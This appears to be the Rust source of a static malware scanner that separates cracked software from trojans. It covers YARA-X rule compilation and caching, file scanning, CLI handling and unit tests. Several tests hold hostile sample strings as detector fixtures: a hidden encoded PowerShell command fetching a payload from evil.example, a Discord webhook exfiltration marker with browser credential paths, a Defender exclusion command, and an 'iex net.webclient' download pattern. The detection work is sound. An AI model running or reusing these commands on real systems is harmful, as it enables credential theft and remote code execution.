    let mut skipped = 0usize;
    for chunk in blocks.chunks(64) {
        let mut combined = String::with_capacity(imports.len() + 16384);
        if !imports.is_empty() {
            combined.push_str(&imports);
            combined.push('\n');
        }
        for b in chunk {
            combined.push_str(b);
            combined.push('\n');
        }

        let mut tc = yara_x::Compiler::new();
        tc.relaxed_re_syntax(true);
        if tc.add_source(combined.as_str()).is_ok()
            && compiler.add_source(combined.as_str()).is_ok()
        {
            loaded += chunk.len();
            continue;
        }

        for b in chunk {
            let mut single = String::with_capacity(imports.len() + b.len() + 4);
            if !imports.is_empty() {
                single.push_str(&imports);
                single.push('\n');
            }
            single.push_str(b);
            let mut sc = yara_x::Compiler::new();
            sc.relaxed_re_syntax(true);
            if sc.add_source(single.as_str()).is_ok()
                && compiler.add_source(single.as_str()).is_ok()
            {
                loaded += 1;
            } else {
                skipped += 1;
            }
        }
    }

    if skipped > 0 {
        errors.push(format!(
            "{fname}: loaded {loaded} rules ({skipped} legacy rules skipped for yara-x compatibility)"
        ));
    }
    loaded
}

fn get_or_compile_yara_rules(rules_dir: &Path) -> Option<Arc<CachedYaraRules>> {
    let mut rule_paths = Vec::new();
    if let Ok(rd) = fs::read_dir(rules_dir) {
        for entry in rd.flatten() {
            let p = entry.path();
            if p.is_file() {
                if let Some(ext) = p.extension().and_then(|e| e.to_str()) {
                    if ext.eq_ignore_ascii_case("yar") || ext.eq_ignore_ascii_case("yara") {
                        rule_paths.push(p);
                    }
                }
            }
        }
    }
    rule_paths.sort();
    if rule_paths.is_empty() {
        return None;
    }

    let mut fp_parts = Vec::new();
    for rp in &rule_paths {
        let meta = fs::metadata(rp).ok();
        let len = meta.as_ref().map_or(0, |m| m.len());
        let modified = meta
            .and_then(|m| m.modified().ok())
            .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
            .map_or(0, |d| d.as_millis());
        let nm = rp
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_default();
        fp_parts.push(format!("{nm}:{len}:{modified}"));
    }
    let fingerprint = fp_parts.join("|");
    let dir_key = rules_dir.to_path_buf();

    let cache = YARA_RULES_CACHE.get_or_init(|| Mutex::new(HashMap::new()));
    if let Ok(guard) = cache.lock() {
        if let Some(existing) = guard.get(&dir_key) {
            if existing.fingerprint == fingerprint {
                return Some(existing.clone());
            }
        }
    }

    let disk_cache = rules_dir.join(YARA_CACHE_FILE);
    if let Some(cached) = read_yara_cache(&disk_cache, &fingerprint) {
        let bundle = Arc::new(cached);
        if let Ok(mut guard) = cache.lock() {
            guard.insert(dir_key, bundle.clone());
        }
        return Some(bundle);
    }

    let mut compiler = yara_x::Compiler::new();
    compiler.relaxed_re_syntax(true);
    let mut loaded_files = Vec::new();
    let mut errors = Vec::new();
    let mut total_rules = 0usize;

    for rp in &rule_paths {
        let fname = rp
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_default();
        match fs::read_to_string(rp) {
            Ok(src) => {
                let count = compile_yara_file_resilient(&mut compiler, &fname, &src, &mut errors);
                if count > 0 {
                    total_rules += count;
                    loaded_files.push(format!("{fname} ({count})"));
                } else {
                    errors.push(format!("{fname}: 0 compatible rules compiled"));
                }
            }
            Err(e) => errors.push(format!("{fname}: {e}")),
        }
    }

    if loaded_files.is_empty() {
        return None;
    }

    let bundle = Arc::new(CachedYaraRules {
        fingerprint,
        rules: compiler.build(),
        rule_files: loaded_files,
        loaded_rule_count: total_rules,
        errors,
    });

    write_yara_cache(&disk_cache, &bundle);
    if let Ok(mut guard) = cache.lock() {
        guard.insert(dir_key, bundle.clone());
    }
    Some(bundle)
}

/// Compiled rules are cached next to their sources because every scan runs in a fresh process.
const YARA_CACHE_FILE: &str = "yara-compiled.cache";

fn yara_cache_header(fingerprint: &str) -> String {
    format!("crackortrap-yara:{}:{fingerprint}", env!("CARGO_PKG_VERSION"))
}

fn read_yara_cache(path: &Path, fingerprint: &str) -> Option<CachedYaraRules> {
    let raw = fs::read(path).ok()?;
    let split = raw.iter().position(|b| *b == b'\n')?;
    let meta: Value = serde_json::from_slice(&raw[..split]).ok()?;
    if meta["header"].as_str()? != yara_cache_header(fingerprint) {
        return None;
    }
    let strings = |key: &str| -> Option<Vec<String>> {
        serde_json::from_value(meta[key].clone()).ok()
    };
    Some(CachedYaraRules {
        fingerprint: fingerprint.to_string(),
        rules: yara_x::Rules::deserialize(&raw[split + 1..]).ok()?,
        rule_files: strings("files")?,
        loaded_rule_count: meta["count"].as_u64()? as usize,
        errors: strings("errors")?,
    })
}

/// Best effort: a read-only rules folder only means the rules are compiled again next time.
fn write_yara_cache(path: &Path, bundle: &CachedYaraRules) {
    let meta = json!({
        "header": yara_cache_header(&bundle.fingerprint),
        "files": bundle.rule_files,
        "count": bundle.loaded_rule_count,
        "errors": bundle.errors,
    });
    let mut raw = meta.to_string().into_bytes();
    raw.push(b'\n');
    if bundle.rules.serialize_into(&mut raw).is_err() {
        return;
    }
    // Write to a private name first: another scan may be reading or writing the cache right now.
    let tmp = path.with_extension(format!("{}.tmp", std::process::id()));
    if fs::write(&tmp, raw).is_err() || fs::rename(&tmp, path).is_err() {
        let _ = fs::remove_file(&tmp);
    }
}

fn run_yarax_scan(filepath: &Path, rules_dir: &Path, size_bytes: u64) -> YaraScanReport {
    let Some(bundle) = get_or_compile_yara_rules(rules_dir) else {
        return YaraScanReport {
            engine: "yara-x (no rules)".into(),
            available: false,
            rule_files: vec![],
            loaded_rule_count: 0,
            matches: vec![],
            errors: vec![format!(
                "No usable YARA rules (*.yar) found in {}",
                rules_dir.display()
            )],
        };
    };

    let mut errors = bundle.errors.clone();
    let mut scanner = yara_x::Scanner::new(&bundle.rules);
    scanner.set_timeout(std::time::Duration::from_secs(20));

    let scan_bytes_res = if size_bytes <= 250 * 1024 * 1024 {
        fs::read(filepath)
    } else {
        errors.push("File is larger than 250 MB: only the first 32 MB were scanned".into());
        File::open(filepath).and_then(|f| {
            let mut buf = Vec::new();
            f.take(32 * 1024 * 1024).read_to_end(&mut buf)?;
            Ok(buf)
        })
    };

    let mut matches = Vec::new();
    match scan_bytes_res {
        Ok(data) => match scanner.scan(&data) {
            Ok(results) => {
                for rule in results.matching_rules() {
                    let mut category = String::new();
                    let mut severity = String::new();
                    let mut description = String::new();
                    let mut score: Option<i64> = None;

                    for (k, v) in rule.metadata() {
                        match (k, v) {
                            ("score", yara_x::MetaValue::Integer(i)) => {
                                score = Some(i);
                            }
                            (key, val) => {
                                let s = match val {
                                    yara_x::MetaValue::String(s) => s.to_string(),
                                    yara_x::MetaValue::Integer(i) => i.to_string(),
                                    yara_x::MetaValue::Float(f) => f.to_string(),
                                    yara_x::MetaValue::Bool(b) => b.to_string(),
                                    yara_x::MetaValue::Bytes(b) => {
                                        String::from_utf8_lossy(b).to_string()
                                    }
                                };
                                match key {
                                    "category" => category = s,
                                    "severity" => severity = s,
                                    "description" => description = s,
                                    _ => {}
                                }
                            }
                        }
                    }

                    if category.is_empty() {
                        let id_low = rule.identifier().to_lowercase();
                        category = if id_low.contains("hacktool")
                            || id_low.contains("crack")
                            || id_low.contains("pua")
                        {
                            "crack_or_hacktool".to_string()
                        } else {
                            "yara_forge_malware".to_string()
                        };
                    }
                    if severity.is_empty() {
                        severity = match score {
                            Some(s) if s >= 85 => "critical".to_string(),
                            Some(s) if s >= 75 => "high".to_string(),
                            Some(s) if s >= 65 => "medium".to_string(),
                            _ => "info".to_string(),
                        };
                    }

                    let matched_patterns: Vec<String> = rule
                        .patterns()
                        .filter(|p| p.matches().len() > 0)
                        .map(|p| p.identifier().to_string())
                        .take(12)
                        .collect();

                    matches.push(YaraMatch {
                        rule: rule.identifier().to_string(),
                        category,
                        severity,
                        description,
                        matched_patterns,
                    });
                }
            }
            Err(e) => errors.push(format!("YARA-X scan error: {e}")),
        },
        Err(e) => errors.push(format!("File read error: {e}")),
    }

    YaraScanReport {
        engine: format!("yara-x (native Rust, {} rules)", bundle.loaded_rule_count),
        available: true,
        rule_files: bundle.rule_files.clone(),
        loaded_rule_count: bundle.loaded_rule_count,
        matches,
        errors,
    }
}

fn analyze_file(filepath: &Path, rules_dir: &Path, deep_pe_yarax: bool) -> Result<LocalStaticReport> {
    let metrics = compute_basic_metrics(filepath, &|| Ok(true))?;
    if !deep_pe_yarax {
        return Ok(build_hash_only_report(
            metrics,
            "Skipped (Local PE & YARA-X disabled)",
            "yara-x (skipped)",
            None,
        ));
    }

    let ind = load_indicators(Some(rules_dir));
    let size = metrics.total_size;
    let (authenticode, ioc_strings, yarax, pe_analysis, archive_analysis, lnk_analysis) =
        std::thread::scope(|s| {
            let sig = s.spawn(|| check_authenticode_signature(filepath));
            let ioc = s.spawn(|| extract_ioc_strings(filepath, size, &ind));
            let yara = s.spawn(|| run_yarax_scan(filepath, rules_dir, size));
            let pe = s.spawn(|| analyze_pe(filepath, size, &ind));
            let archive = analyze_archive(filepath, &metrics.magic_bytes, &metrics.ext);
            let lnk = analyze_lnk(filepath, &metrics.magic_bytes, &metrics.ext, &ind);
            // A crash in one analyzer on a hostile file must not discard the other results.
            (
                sig.join().unwrap_or_else(|_| json!({"Status": "CheckFailed"})),
                ioc.join().unwrap_or_default(),
                yara.join().unwrap_or_else(|_| YaraScanReport {
                    engine: "yara-x (failed)".into(),
                    errors: vec!["YARA-X crashed while scanning this file".into()],
                    ..Default::default()
                }),
                pe.join().unwrap_or(None),
                archive,
                lnk,
            )
        });

    Ok(LocalStaticReport {
        file_name: metrics.file_name,
        file_path: metrics.abs_path,
        extension: metrics.ext,
        sha256: metrics.sha256,
        sha1: metrics.sha1,
        md5: metrics.md5,
        size_bytes: metrics.total_size,
        size_human: format_size(metrics.total_size),
        magic_hex: metrics.magic_hex,
        detected_format: metrics.detected_format,
        overall_entropy: metrics.overall_entropy,
        authenticode,
        pe_analysis,
        archive_analysis,
        lnk_analysis,
        ioc_strings,
        yarax,
        origin: None,
        comparison: None,
    })
}

fn run_cli() -> Result<()> {
    let mut args = std::env::args_os().skip(1);
    let mut rules_dir: Option<PathBuf> = None;
    let mut hash_only = false;
    let mut original: Option<PathBuf> = None;
    let mut target: Option<PathBuf> = None;

    while let Some(arg) = args.next() {
        let s = arg.to_string_lossy();
        match s.as_ref() {
            "--rules-dir" => {
                let next = args
                    .next()
                    .ok_or_else(|| anyhow!("--rules-dir requires a path"))?;
                rules_dir = Some(PathBuf::from(next));
            }
            "--hash-only" => hash_only = true,
            "--compare" => {
                let next = args.next().ok_or_else(|| anyhow!("--compare requires the original file"))?;
                original = Some(PathBuf::from(next));
            }
            _ if target.is_none() => target = Some(PathBuf::from(arg)),
            _ => return Err(anyhow!("Unexpected argument: {s}")),
        }
    }

    let filepath = target.ok_or_else(|| {
        anyhow!("Usage: crackortrap-static [--rules-dir <dir>] [--hash-only] [--compare <original>] <filepath>")
    })?;
    let rules_dir = rules_dir.unwrap_or_else(|| PathBuf::from("rules"));
    let reply = match original {
        Some(original) => serde_json::to_vec(&file_compare::compare_files(&filepath, &original, &rules_dir)?)?,
        None => serde_json::to_vec(&analyze_file(&filepath, &rules_dir, !hash_only)?)?,
    };

    let stdout = io::stdout();
    let mut lock = stdout.lock();
    lock.write_all(&reply)?;
    lock.flush()?;
    Ok(())
}

fn main() {
    if let Err(err) = run_cli() {
        eprintln!("{err:#}");
        std::process::exit(1);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_yarax_crack_vs_trojan() {
        let rules_path = Path::new("rules/threat_and_crack.yar");
        if !rules_path.is_file() {
            return;
        }
        let src = fs::read_to_string(rules_path).unwrap();
        let mut compiler = yara_x::Compiler::new();
        compiler.add_source(src.as_str()).unwrap();
        let rules = compiler.build();
        let mut scanner = yara_x::Scanner::new(&rules);

        let benign_crack = b"Goldberg steam_emu.ini steam_settings UPX0 UPX1";
        let hits: Vec<String> = scanner
            .scan(benign_crack)
            .unwrap()
            .matching_rules()
            .map(|r| r.identifier().to_string())
            .collect();
        assert!(hits.contains(&"Context_Crack_Or_SteamEmu_Markers".to_string()));
        assert!(!hits.iter().any(|h| h.starts_with("NonCrack_")));

        let trojan = b"Goldberg steam_emu.ini Google\\Chrome\\User Data Login Data Local State https://discord.com/api/webhooks/1234567890/abc Add-MpPreference -ExclusionPath C:\\";
        let trojan_hits: Vec<String> = scanner
            .scan(trojan)
            .unwrap()
            .matching_rules()
            .map(|r| r.identifier().to_string())
            .collect();
        assert!(trojan_hits.contains(&"NonCrack_Browser_Credential_Theft".to_string()));
        assert!(trojan_hits.contains(&"NonCrack_Discord_Or_Telegram_Exfiltration".to_string()));
        assert!(trojan_hits.contains(&"NonCrack_Defender_Tampering_Or_Ransom_Prep".to_string()));
    }

    #[test]
    fn benign_urls_are_matched_by_host_only() {
        assert!(is_benign_url("http://ocsp.digicert.com/abc"));
        assert!(is_benign_url("http://www.w3.org/2001/XMLSchema"));
        assert!(is_benign_url("http://www.microsoft.com/pki/certs/x.crt"));
        assert!(!is_benign_url("https://evil.example/?ref=digicert.com"));
        assert!(!is_benign_url("https://notdigicert.com/payload"));
        assert!(!is_benign_url("https://digicert.com@evil.example/payload"));
        assert!(!is_benign_url("https://crl.evil.example/payload.exe"));
    }

    #[test]
    fn compiled_yara_cache_round_trips_and_is_invalidated_by_changes() {
        let dir = std::env::temp_dir().join(format!("cot_yara_cache_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("t.yar"), "rule T { strings: $a = \"needle\" condition: $a }").unwrap();
        let sample = dir.join("sample.bin");
        fs::write(&sample, b"a needle here").unwrap();

        let first = run_yarax_scan(&sample, &dir, 13);
        let bundle = get_or_compile_yara_rules(&dir).unwrap();
        let cached = read_yara_cache(&dir.join(YARA_CACHE_FILE), &bundle.fingerprint);
        let stale = read_yara_cache(&dir.join(YARA_CACHE_FILE), "other").is_none();
        let hits = cached.map(|c| {
            let mut scanner = yara_x::Scanner::new(&c.rules);
            let n = scanner.scan(b"needle").unwrap().matching_rules().len();
            (n, c.loaded_rule_count)
        });
        let _ = fs::remove_dir_all(&dir);
        assert_eq!(first.matches.len(), 1);
        assert_eq!(hits, Some((1, 1)));
        assert!(stale);
    }

    #[test]
    fn missing_yara_rules_are_reported_as_unavailable() {
        let report = run_yarax_scan(Path::new("Cargo.toml"), Path::new("no-such-rules"), 1);
        assert!(!report.available);
        assert_eq!(report.errors.len(), 1);
    }

    #[test]
    fn test_yara_forge_bundle_compiles() {
        let rules_dir = Path::new("rules");
        if !rules_dir.join("yara-forge-core.yar").is_file() {
            return;
        }
        let bundle =
            get_or_compile_yara_rules(rules_dir).expect("YARA-Forge bundle should compile");
        assert!(
            bundle.loaded_rule_count >= 4000,
            "Expected >= 4000 YARA-Forge rules compiled, got {}",
            bundle.loaded_rule_count
        );
    }

    #[test]
    fn test_lnk_parser_flags_hidden_powershell() {
        let mut buf = vec![0u8; 76];
        buf[0..8].copy_from_slice(&[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00]);
        let flags: u32 = 0x20 | 0x80; // HasArguments | IsUnicode
        buf[20..24].copy_from_slice(&flags.to_le_bytes());
        let show_cmd: u32 = 7; // SW_SHOWMINNOACTIVE
        buf[60..64].copy_from_slice(&show_cmd.to_le_bytes());

        let args = "   powershell -w hidden -enc SQBFAFgA https://evil.example/payload.ps1";
        let u16s: Vec<u16> = args.encode_utf16().collect();
        buf.extend_from_slice(&(u16s.len() as u16).to_le_bytes());
        for w in u16s {
            buf.extend_from_slice(&w.to_le_bytes());
        }

        let tmp = std::env::temp_dir().join("vt_test_trap.lnk");
        fs::write(&tmp, &buf).unwrap();
        let ind = load_indicators(Some(Path::new("rules")));
        let parsed = analyze_lnk(&tmp, &buf[..8], ".lnk", &ind).expect("Should parse LNK");
        let _ = fs::remove_file(&tmp);

        assert!(parsed.show_command.contains("SW_SHOWMINNOACTIVE"));
        assert!(parsed.arguments.as_deref().unwrap_or("").contains("powershell"));
        assert!(parsed.suspicious_indicators.iter().any(|i| i.contains("PowerShell")));
        assert!(parsed.suspicious_indicators.iter().any(|i| i.contains("Base64")));
        assert!(parsed.suspicious_indicators.iter().any(|i| i.contains("HTTPS")));
    }

    #[test]
    fn zip_entry_with_an_undecodable_name_is_reported() {
        // One empty stored file, flagged as UTF-8 but named with a byte that is not.
        let name = b"evil\xff.exe";
        let fields = |out: &mut Vec<u8>| {
            out.extend([20, 0, 0, 0x08]); // version needed, flags: UTF-8 name
            out.extend([0; 18]); // method, time, date, CRC and both sizes
            out.extend([name.len() as u8, 0, 0, 0]); // name and extra field lengths
        };
        let mut zip = b"PK\x03\x04".to_vec();
        fields(&mut zip);
        zip.extend(name);
        let directory = zip.len();
        zip.extend(b"PK\x01\x02\x14\x00");
        fields(&mut zip);
        zip.extend([0; 14]); // comment length, disk, attributes and header offset
        zip.extend(name);
        let size = zip.len() - directory;
        zip.extend(b"PK\x05\x06\0\0\0\0\x01\0\x01\0");
        zip.extend((size as u32).to_le_bytes());
        zip.extend((directory as u32).to_le_bytes());
        zip.extend([0, 0]);

        let path = std::env::temp_dir().join(format!("cot_zip_name_{}.zip", std::process::id()));
        std::fs::write(&path, &zip).unwrap();
        let report = analyze_archive(&path, b"PK\x03\x04", ".zip");
        std::fs::remove_file(&path).unwrap();
        let report = report.expect("the archive should open");
        assert_eq!(report.total_entries, 1);
        assert_eq!(report.risky_nested_files.len(), 1);
        assert!(report.risky_nested_files[0].ends_with(".exe"));
    }

    #[test]
    fn plain_words_match_whole_words_only() {
        assert!(contains_flag("powershell iex (new-object net.webclient)", "iex"));
        assert!(contains_flag("...|iex", "iex"));
        assert!(!contains_flag("c:\\program files\\internet explorer\\iexplore.exe", "iex"));
        assert!(contains_flag("powershell -encodedcommand x", "-enc"));
    }
}
